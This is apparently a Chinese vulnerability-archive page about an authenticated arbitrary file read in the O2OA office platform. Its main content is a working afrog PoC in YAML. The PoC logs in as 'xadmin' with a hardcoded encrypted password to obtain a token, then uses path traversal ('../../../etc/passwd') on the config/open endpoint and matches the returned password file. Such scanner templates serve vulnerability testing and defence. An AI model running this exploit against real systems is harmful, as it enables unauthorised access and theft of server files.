---
title: 'o2oa-open-read-file: O2OA open 后台任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: zoneland
product: O2OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/o2oa-open-read-file.yaml
biupoc_url: https://poc.biu.life/ti/cjiiKlrtNY24iU-WcK8jdLIB9JwHO9eou5blZ7_Yp9uoi3cHN7bWmG-Sv2hszPjVZF7jXfBOA-gHUkfE9z895DFksAB4NmVZg7hR5h3vLttE_NYP_Q
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/O2OA-open-%E5%90%8E%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/Apibug/SecPost/blob/main/O2OA%20open%20%E5%90%8E%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://novysodope.github.io/2021/11/01/65/
- https://poc.cdxiaodong.life/
- https://www.saury.net/poc-navigation
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/_sidebar.md
- https://peiqi.wgpsec.org/wiki/oa/O2OA/O2OA%20invoke%20%E5%90%8E%E5%8F%B0%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%20CNVD-2020-18740.html
- https://cn-sec.com/archives/1661625.html
---

# o2oa-open-read-file: O2OA open 后台任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cjiiKlrtNY24iU-WcK8jdLIB9JwHO9eou5blZ7_Yp9uoi3cHN7bWmG-Sv2hszPjVZF7jXfBOA-gHUkfE9z895DFksAB4NmVZg7hR5h3vLttE_NYP_Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：O2OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

O2OA系统 open 接口存在任意文件读取漏洞。攻击者可利用漏洞读取任意文件。 title=="O2OA"

## PoC

```yaml
id: o2oa-open-read-file

info:
  name: O2OA open 后台任意文件读取漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    O2OA系统 open 接口存在任意文件读取漏洞。攻击者可利用漏洞读取任意文件。 title=="O2OA"
  tags: o2,open,fileread
  created: 2024/06/25

rules:
  r0:
    request:
      method: POST
      path: /x_organization_assemble_authentication/jaxrs/authentication/captcha?v=7.3&lg6aq1g1
      headers:
        Content-Type: application/json; charset=UTF-8
        Cookie: x-token=anonymous
        Authorization: anonymous
      body: |
        {"credential":"xadmin","password":"Kn2Q3eM/KMmNrM287ju4ELXjA63+86QJOQ4mE6ASnn6mdUmp6K4gfarzQxGzl1VwFbskPkk5p34uCEbm4WDa9LYjB7e/GtFpSakHkb3HVc7EmZF9Reap/ci2Ern00lMJIl4/1RFYGNO1MYNJtEAfcG8NVpgG7FaFAm8Dbw+Tb9U=","isEncrypted":"y"}
    expression: response.status ==200 && response.body.bcontains(b'"employee":') && response.body.bcontains(b'"success"') && response.body.bcontains(b'"xadmin"')
    output:
      search: '"\"token\": \"(?P<token>.+)\",".bsubmatch(response.body)'
      token: search["token"]
  r1:
    request:
      method: POST
      path: /x_program_center/jaxrs/config/open?v=6.3
      headers:
        Content-Type: application/json; charset=UTF-8
        Authorization: "{{token}}"
      body: |
        {"fileName":"../../../etc/passwd"}
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_o2oa-open-read-file-o2oa-open-后台任意文件读取漏洞.yaml`](../../pocs/2025/2025_o2oa-open-read-file-o2oa-open-后台任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/o2oa-open-read-file.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/O2OA-open-%E5%90%8E%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/Apibug/SecPost/blob/main/O2OA%20open%20%E5%90%8E%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://novysodope.github.io/2021/11/01/65/
- https://poc.cdxiaodong.life/
- https://www.saury.net/poc-navigation
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/_sidebar.md
- https://peiqi.wgpsec.org/wiki/oa/O2OA/O2OA%20invoke%20%E5%90%8E%E5%8F%B0%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%20CNVD-2020-18740.html
- https://cn-sec.com/archives/1661625.html
